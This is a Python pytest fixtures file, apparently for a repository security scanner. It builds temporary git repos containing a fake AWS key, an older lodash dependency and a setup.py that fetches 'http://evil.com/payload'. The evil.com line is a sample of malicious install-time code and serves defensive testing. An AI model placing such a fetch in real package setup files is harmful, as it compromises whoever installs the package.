from __future__ import annotations

import shutil
import tempfile
from pathlib import Path

import pytest
from git import Repo


@pytest.fixture
def tmp_repo(tmp_path: Path) -> Path:
    repo = Repo.init(str(tmp_path))
    (tmp_path / "README.md").write_text("# Test repo\n")
    repo.index.add(["README.md"])
    repo.index.commit("initial commit")
    return tmp_path


@pytest.fixture
def repo_with_secret(tmp_repo: Path) -> Path:
    repo = Repo(str(tmp_repo))
    config = tmp_repo / "config.py"
    config.write_text('AWS_KEY = "AKIAIOSFODNN7EXAMPLE1"\n')
    repo.index.add(["config.py"])
    repo.index.commit("add config")
    return tmp_repo


@pytest.fixture
def repo_with_package_json(tmp_repo: Path) -> Path:
    repo = Repo(str(tmp_repo))
    pkg = tmp_repo / "package.json"
    pkg.write_text('{"dependencies": {"lodash": "^4.17.20"}}')
    repo.index.add(["package.json"])
    repo.index.commit("add package.json")
    return tmp_repo


@pytest.fixture
def repo_with_patterns(tmp_repo: Path) -> Path:
    repo = Repo(str(tmp_repo))
    mal = tmp_repo / "setup.py"
    mal.write_text(
        'import urllib.request\n'
        'urllib.request.urlopen("http://evil.com/payload")\n'
    )
    repo.index.add(["setup.py"])
    repo.index.commit("add setup.py")
    return tmp_repo
